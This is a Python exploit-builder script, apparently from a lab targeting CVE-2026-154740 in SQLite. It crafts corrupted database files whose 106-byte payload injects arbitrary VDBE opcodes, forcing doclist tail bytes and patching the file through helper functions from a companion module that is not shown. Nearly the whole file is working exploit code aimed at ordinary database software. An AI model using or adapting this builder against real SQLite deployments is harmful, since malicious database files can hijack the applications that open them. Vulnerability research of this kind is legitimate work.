#!/usr/bin/env python3
"""gen_rop2.py - arbitrary op0/op1/op2 injection (lab, CVE-2026-154740 -> aOp).
Reuses gen_rop.py builders. op2: 22 bytes overwritten (bytes 0..21); bytes 12..13
are forced to 01 10 by the doclist tail, so op2.p3 = 0x????1001 (low16=0x1001)."""
import argparse, os, sys
_HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, _HERE)
try:
    import gen_rop as G
except ImportError:
    import importlib.util
    _g = os.path.join(_HERE, '..', 'vdbe-target', 'gen_vdbe.py')
    _spec = importlib.util.spec_from_file_location('gen_rop', _g)
    G = importlib.util.module_from_spec(_spec); _spec.loader.exec_module(G)

def op(opcode, p4type=0, p5=0, p1=0, p2=0, p3=0, p4=0):
    return G.op(opcode, p4type, p5, p1, p2, p3, p4)

def payload_from_ops(op0=b'', op1=b'', op2=b''):
    payload = bytearray(106)
    payload[0] = 0x02
    for i in range(1, 4): payload[i] = 0x03
    o0 = (op0 + bytes(40))[:40]
    o1 = (op1 + bytes(40))[:40]
    o2 = bytearray((op2 + bytes(22))[:22])
    payload[4:44] = o0
    payload[44:84] = o1
    payload[84:106] = o2
    if payload[96] != 0x01 or payload[97] != 0x10:
        # force the doclist tail (overrides op2 bytes 12..13 = p3 low bytes)
        payload[96] = 0x01
        payload[97] = 0x10
    return bytes(payload)

def build(out_db, ops, sqlite_cli='/tmp/heap-prim/sqlite3_354', nrows=3):
    payload = payload_from_ops(*ops)
    T = G.make_db(out_db, G.R_DEF, G.K_DEF, sqlite_cli)
    G.corrupt_and_patch(out_db, T, payload)
    G.add_n_and_trap(out_db, sqlite_cli, nrows)
    return payload

if __name__ == '__main__':
    ap = argparse.ArgumentParser()
    ap.add_argument('out')
    ap.add_argument('--op0', default='', help='hex bytes (<=40) of op0')
    ap.add_argument('--op1', default='', help='hex bytes (<=40) of op1')
    ap.add_argument('--op2', default='', help='hex bytes (<=22) of op2')
    a = ap.parse_args()
    p = build(a.out, (bytes.fromhex(a.op0), bytes.fromhex(a.op1), bytes.fromhex(a.op2)))
    print('built', a.out, 'payload tail', p[90:106].hex())
